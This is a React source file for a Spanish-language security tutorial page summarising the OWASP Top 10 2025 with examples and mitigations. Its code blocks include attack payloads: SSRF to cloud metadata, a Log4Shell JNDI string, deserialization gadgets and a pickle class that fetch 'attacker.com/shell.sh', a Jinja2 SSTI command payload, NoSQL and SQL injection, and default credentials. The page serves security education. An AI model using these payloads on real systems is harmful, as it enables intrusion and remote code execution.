// frontend/src/components/Hackademy/pages/OWASPTop10.jsx
import React, { useState } from 'react';
import './pages.css';

const OWASPTop10 = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Web &gt; OWASP Top 10 2025
        </div>
        <h1 className="tutorial-title">OWASP Top 10 2025</h1>
        <p className="tutorial-subtitle">
          Publicado en diciembre 2025. Cambios estructurales: SSRF absorbido por A01, Supply Chain al #3, y una categoría completamente nueva.
        </p>
        <div className="tutorial-meta">
          <span>🕒 40 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ OWASP 2025, Web Security, Pentesting, Bug Bounty</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="image-container">
          <img 
            src="/owasp2025.png" 
            alt="OWASP Top 10 2025 - Comparativa 2021→2025" 
            style={{ maxWidth: '100%', borderRadius: '8px', border: '1px solid #333' }}
          />
          <p className="image-caption">
            Comparativa OWASP Top 10 2021 → 2025. Fuente: OWASP Foundation
          </p>
        </div>

        <h2>📊 OWASP TOP 10 2025: LISTADO OFICIAL</h2>

        <div className="note-box" style={{ borderLeftColor: '#00ff88', background: 'rgba(0,255,136,0.05)' }}>
          <strong>✅ FUENTE: owasp.org - Publicado Diciembre 2025</strong>
          <p style={{ marginTop: '0.5rem' }}>
            Esta es la versión final del OWASP Top 10 2025. Los cambios más significativos son: 
            SSRF integrado en A01, Security Misconfiguration asciende al #2, 
            Software Supply Chain Failures como categoría expandida en #3, 
            y la incorporación de Mishandling of Exceptional Conditions como nueva categoría en A10 [citation:1][citation:2][citation:5].
          </p>
        </div>

        {/* TABLA OFICIAL OWASP 2025 */}
        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>2025</th>
                <th>Categoría</th>
                <th>Cambio vs 2021</th>
                <th>Detalle crítico</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A01:2025</strong></td>
                <td><strong>Broken Access Control</strong></td>
                <td style={{color: '#ffaa00'}}>= (mismo #1)</td>
                <td><strong>INCORPORA SSRF.</strong> 40 CWEs. 3.74% de apps tienen al menos una [citation:1][citation:6]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A02:2025</strong></td>
                <td><strong>Security Misconfiguration</strong></td>
                <td style={{color: '#00ff88'}}>⬆️ SUBE del #5</td>
                <td>3.00% de apps. 100% tiene alguna misconfig. XXE incluido [citation:5][citation:7]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A03:2025</strong></td>
                <td><strong>Software Supply Chain Failures</strong></td>
                <td style={{color: '#00ff88'}}>⬆️ SUBE (EXPANDE)</td>
                <td>Antes "Vulnerable and Outdated Components". #1 en encuesta comunitaria [citation:2][citation:4][citation:7]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A04:2025</strong></td>
                <td><strong>Cryptographic Failures</strong></td>
                <td style={{color: '#ff8888'}}>⬇️ BAJA del #2</td>
                <td>3.80% de apps. Sigue siendo crítico por compliance [citation:1][citation:5]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A05:2025</strong></td>
                <td><strong>Injection</strong></td>
                <td style={{color: '#ff8888'}}>⬇️ BAJA del #3</td>
                <td>SQLi + XSS. Frameworks ayudan, frameworks mal implementados siguen doliendo [citation:5][citation:8]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A06:2025</strong></td>
                <td><strong>Insecure Design</strong></td>
                <td style={{color: '#ff8888'}}>⬇️ BAJA del #4</td>
                <td>Threat modeling avanza, pero diseño inseguro sigue presente [citation:5][citation:8]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A07:2025</strong></td>
                <td><strong>Authentication Failures</strong></td>
                <td style={{color: '#ffaa00'}}>≈ Renombrado</td>
                <td>Antes "Identification and Authentication Failures" [citation:2][citation:5]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A08:2025</strong></td>
                <td><strong>Software or Data Integrity Failures</strong></td>
                <td style={{color: '#ffaa00'}}>= (mismo #8)</td>
                <td>Insecure deserialization + trust boundaries [citation:5][citation:7]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#ff4444'}}>A09:2025</strong></td>
                <td><strong>Logging & Alerting Failures</strong></td>
                <td style={{color: '#ffaa00'}}>≈ Renombrado</td>
                <td>Antes "Security Logging and Monitoring". Énfasis en ALERTAS [citation:1][citation:7]</td>
              </tr>
              <tr>
                <td><strong style={{color:'#00ff88'}}>A10:2025</strong></td>
                <td><strong>Mishandling of Exceptional Conditions</strong></td>
                <td style={{color: '#00ff88'}}>🆕 NUEVO</td>
                <td><strong>Única categoría nueva.</strong> Fail open, error handling, lógica en bordes [citation:5][citation:6][citation:9]</td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>🔬 ANÁLISIS POR CATEGORÍA (OWASP 2025 FINAL)</h2>

        {/* ========== A01: BROKEN ACCESS CONTROL ========== */}
        <h3>A01:2025 - Broken Access Control (INCLUYE SSRF)</h3>
        <div className="code-block">
          <div className="code-header">
            <span>SSRF ahora es parte de Access Control</span>
            <button className="copy-button" onClick={() => handleCopy('SSRF es A01, no A10', 'code-ssrf')}>
              {copied === 'code-ssrf' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 🔥 CAMBIO ESTRUCTURAL OWASP 2025:
# SSRF (Server-Side Request Forgery) DEJA DE SER CATEGORÍA INDEPENDIENTE.
# Se movió a A01: Broken Access Control.

# RAZÓN OFICIAL (OWASP): SSRF es un bypass de control de acceso
# hacia servicios internos/metadata/endpoints restringidos.

# EJEMPLO: SSRF a metadata AWS (AHORA A01, no A10)
GET /fetch?url=http://169.254.169.254/latest/meta-data/

# EJEMPLO: SSRF a internal admin panel
GET /proxy?url=http://internal-admin:8080/delete-user?id=1

# MITIGACIÓN DESDE A01:
- Whitelist estricta de destinos permitidos
- Denegar rangos 169.254.0.0/16, 127.0.0.0/8, 0.0.0.0/8
- IMDSv2 obligatorio en cloud (metadata requiere header)
- Validación de URL con parseo RFC-compliant`}
          </code></pre>
        </div>

        {/* ========== A02: SECURITY MISCONFIGURATION ========== */}
        <h3>A02:2025 - Security Misconfiguration (↑ #5 → #2)</h3>
        <div className="code-block">
          <div className="code-header">
            <span>La categoría que más sube</span>
            <button className="copy-button" onClick={() => handleCopy('3% apps, 100% tienen alguna', 'code-misconfig')}>
              {copied === 'code-misconfig' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 📊 DATO OFICIAL: 3.00% de apps tienen 1+ CWE de misconfig.
# PERO: "100% de las apps testeadas tienen ALGUNA misconfig" [citation:5][citation:7]

# 🔴 AHORA INCLUYE XXE OFICIALMENTE (antes categoría aparte)

# EJEMPLOS CLÁSICOS 2025:
# Directory listing activo
http://target.com/backup/
http://target.com/.git/

# Headers de seguridad faltantes
curl -I https://target.com | grep -i "x-frame\|csp\|hsts"

# Configuraciones por defecto en producción
admin:admin
tomcat:tomcat

# Verbose errors con stack traces
500 - java.sql.SQLException: Column 'password' not found.

# HERRAMIENTAS:
- nuclei -t misconfiguration/
- nikto -h target.com
- testssl.sh para TLS`}
          </code></pre>
        </div>

        {/* ========== A03: SOFTWARE SUPPLY CHAIN FAILURES ========== */}
        <h3>A03:2025 - Software Supply Chain Failures (NUEVA DEFINICIÓN)</h3>
        <div className="warning-box">
          <strong>⚠️ NO es solo "Vulnerable Components":</strong> Es TODO el ecosistema: dependencias, builds, pipelines, distribución, actualizaciones [citation:1][citation:7].
        </div>
        <div className="code-block">
          <pre><code>
{`# 🔴 ALCANCE 2025 (EXPANDIDO):
- Dependencias inseguras (Log4j, struts2, spring4shell)
- Build system compromise (Jenkins, GitHub Actions)
- Update mechanism hijacking (supply chain attacks)
- CI/CD pipeline attacks
- Repo poisoning / dependency confusion
- Malicious packages en npm, PyPI, Maven

# 🔥 DEPENDENCY CONFUSION:
# Subir paquete 'internal-lib' a npm público
# Pip install lo toma del público, no del privado
$ pip install internal-lib  # ← del atacante

# 🔥 LOG4SHELL (CVE-2021-44228):
GET /search?q=\${jndi:ldap://attacker.com/exploit}

# ✅ MITIGACIÓN 2025:
- SBOM (Software Bill of Materials) obligatorio
- Sigstore / in-toto para firma de artefactos
- SLSA levels (Supply chain Levels for Software Artifacts)
- Repositorio privado forzado + registry mirrors
- Dependency scanning (Snyk, Dependabot, OWASP DC)`}
          </code></pre>
        </div>

        {/* ========== A04 - A06: COMPACTAS ========== */}
        <h3>A04:2025 - Cryptographic Failures (↓ #2 → #4)</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Criptografía débil</span>
            <button className="copy-button" onClick={() => handleCopy('MD5\nSHA1\nHTTP', 'code-crypto')}>
              {copied === 'code-crypto' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 🔴 HTTP en 2025 (sí, sigue pasando)
# 🔴 MD5 para passwords
# 🔴 JWT con HS256 y secret débil
# 🔴 Certificados expirados
# 🔴 HSTS ausente

hashcat -m 16500 jwt.txt rockyou.txt`}
          </code></pre>
        </div>

        <h3>A05:2025 - Injection (↓ #3 → #5)</h3>
        <div className="code-block">
          <div className="code-header">
            <span>SQLi + NoSQL + SSTI</span>
            <button className="copy-button" onClick={() => handleCopy('$ne\n{{7*7}}', 'code-inj')}>
              {copied === 'code-inj' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 🔴 NoSQL Injection (MongoDB)
POST /login
{"user": {"$ne": null}, "password": {"$ne": null}}

# 🔴 SSTI (Jinja2)
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# 🔴 SQLi clásico (sí, sigue vivo)
' OR 1=1-- -`}
          </code></pre>
        </div>

        <h3>A06:2025 - Insecure Design (↓ #4 → #6)</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Lógica de negocio</span>
            <button className="copy-button" onClick={() => handleCopy('Precio negativo\nRace condition', 'code-design')}>
              {copied === 'code-design' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 🔴 Cantidad negativa en carrito
{"quantity": -5}  # Te pagan a ti

# 🔴 Race condition en stock
# 10 requests simultáneas con stock=1
# Todos compran

# 🔴 Reutilización de cupones
# Sin límite por usuario`}
          </code></pre>
        </div>

        {/* ========== A07 - A09: ESTABLES ========== */}
        <h3>A07:2025 - Authentication Failures</h3>
        <div className="code-block">
          <pre><code>
{`# 🔴 2FA bypass (endpoint sin verificación)
POST /login → 200 + token
GET /dashboard → 200 (sin 2FA)

# 🔴 Credenciales por defecto
admin:admin
root:toor

# 🔴 Sesiones que no expiran
Cookie: session=eyJhbGciOiJIUzI1...`}
          </code></pre>
        </div>

        <h3>A08:2025 - Software or Data Integrity Failures</h3>
        <div className="code-block">
          <pre><code>
{`# 🔴 Insecure Deserialization
# Java: ysoserial
java -jar ysoserial.jar CommonsCollections5 'curl attacker.com/shell.sh'

# PHP: phpggc
phpggc Laravel/RCE1 system 'id'

# Python: pickle
import pickle, os
class RCE:
    def __reduce__(self):
        return (os.system, ('curl attacker.com/shell.sh',))`}
          </code></pre>
        </div>

        <h3>A09:2025 - Logging & Alerting Failures</h3>
        <div className="code-block">
          <pre><code>
{`# 🔴 Log injection
username = "admin\\n[INFO] Password changed for admin"

# 🔴 Sin alertas = ataque invisible
# 🔴 Stack traces en producción
# 🔴 No hay SIEM, no hay respuesta`}
          </code></pre>
        </div>

        {/* ========== A10: MISHANDLING OF EXCEPTIONAL CONDITIONS ========== */}
        <h3>A10:2025 - Mishandling of Exceptional Conditions (🆕 NUEVA)</h3>
        <div className="warning-box" style={{ borderLeftColor: '#00ff88' }}>
          <strong>🎯 LA ÚNICA CATEGORÍA NUEVA EN 2025:</strong> 
          No existía en 2021. Entra por primera vez al Top 10 [citation:5][citation:6][citation:9].
        </div>
        <div className="code-block">
          <div className="code-header">
            <span>Fail open, errores, excepciones</span>
            <button className="copy-button" onClick={() => handleCopy('Fail open\nStack trace', 'code-except')}>
              {copied === 'code-except' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 🆕 DEFINICIÓN OFICIAL (CWE 1445):
# "Failures to prevent, detect, or respond to unusual or unpredictable situations"
# - Fail open vulnerabilities
# - Improper error handling
# - Logical errors in edge cases
# - Data leaks via exceptions
# - Uncaught exceptions
# - Missing default cases
# - Null pointer dereference

# 🔴 EJEMPLO CLÁSICO: "FAIL OPEN"
try {
    if (user.isAdmin()) {
        grantAccess();
    }
} catch (Exception e) {
    grantAccess();  // ¡Si hay error, se abre todo!
}

# 🔴 STACK TRACE EN PRODUCCIÓN:
java.sql.SQLException: Column 'password' not found.
    at com.target.dao.UserDAO.findUser(UserDAO.java:45)
# Información de estructura interna expuesta

# 🔴 UNCAUGHT EXCEPTION:
# Aplicación crash - DoS

# 🔴 MISSING DEFAULT CASE:
switch(user.role) {
    case "admin": grantFullAccess(); break;
    case "user": grantLimitedAccess(); break;
    // No default → si role es null o inesperado, comportamiento indefinido
}

# ✅ MITIGACIÓN:
- Fail SECURE (denegar por defecto SIEMPRE)
- Global error handlers / middleware
- Logging sin exposición de detalles
- Pruebas de bordes y casos negativos
- Fuzzing`}
          </code></pre>
        </div>

        <h2>📉 ¿QUÉ PASÓ CON SSRF? (Aclaración)</h2>
        <div className="note-box">
          <p>
            <strong>La imagen muestra "A10:2021 - Server-Side Request Forgery (SSRF)*".</strong> Eso era correcto en 2021. 
            <strong>Para 2025, SSRF fue absorbido por A01: Broken Access Control.</strong> [citation:1][citation:4][citation:7]
          </p>
          <p style={{ marginTop: '0.5rem' }}>
            OWASP explica: "SSRF es un tipo de problema de control de acceso. El servidor es engañado para acceder 
            a recursos que no debería". Por eso ya no tiene categoría propia.
          </p>
        </div>

        <h2>🧪 LABORATORIOS OFICIALES OWASP 2025</h2>
        <div className="tip-box">
          <ul>
            <li><strong>OWASP Juice Shop:</strong> Actualizado con A10 (Exceptional Conditions)</li>
            <li><strong>OWASP WebGoat:</strong> Nuevas lecciones de Supply Chain</li>
            <li><strong>PortSwigger Academy:</strong> Labs de "Mishandling of Exceptional Conditions"</li>
            <li><strong>SecureFlag:</strong> Learning paths oficiales OWASP 2025 [citation:10]</li>
          </ul>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Juice Shop 2025 - Docker</span>
            <button className="copy-button" onClick={() => handleCopy('docker pull bkimminich/juice-shop:2025', 'code-juice')}>
              {copied === 'code-juice' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Versión 2025 con A10 incluido
docker pull bkimminich/juice-shop:2025
docker run -d -p 3000:3000 bkimminich/juice-shop:2025

# Challenges nuevos:
# - "Fail Open" (exceptional conditions)
# - "Dependency Confusion" (supply chain)
# - "Metadata SSRF" (A01)`}
          </code></pre>
        </div>

        <div className="note-box">
          <strong>📌 CONCLUSIÓN:</strong>
          <p style={{ marginTop: '0.5rem' }}>
            OWASP Top 10 2025 consolida el cambio hacia una visión sistémica de la seguridad: 
            SSRF ya no es un riesgo aislado (A01), la cadena de suministro es prioridad (A03), 
            y por primera vez se reconoce oficialmente que <strong>cómo manejas los errores define tu seguridad</strong> (A10).
          </p>
          <p style={{ marginTop: '0.5rem' }}>
            <strong>Fuentes: owasp.org [citation:1], TWCERT/CC [citation:2], SecurityWeek [citation:4], Invicti [citation:5], Fastly [citation:7], MITRE CWE [citation:9].</strong>
          </p>
        </div>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/wireshark" className="nav-button prev">
          ← Wireshark para Pentesters
        </a>
        <a href="/hackademy/android-reverse" className="nav-button next">
          Android Reverse Engineering →
        </a>
      </footer>
    </div>
  );
};

export default OWASPTop10;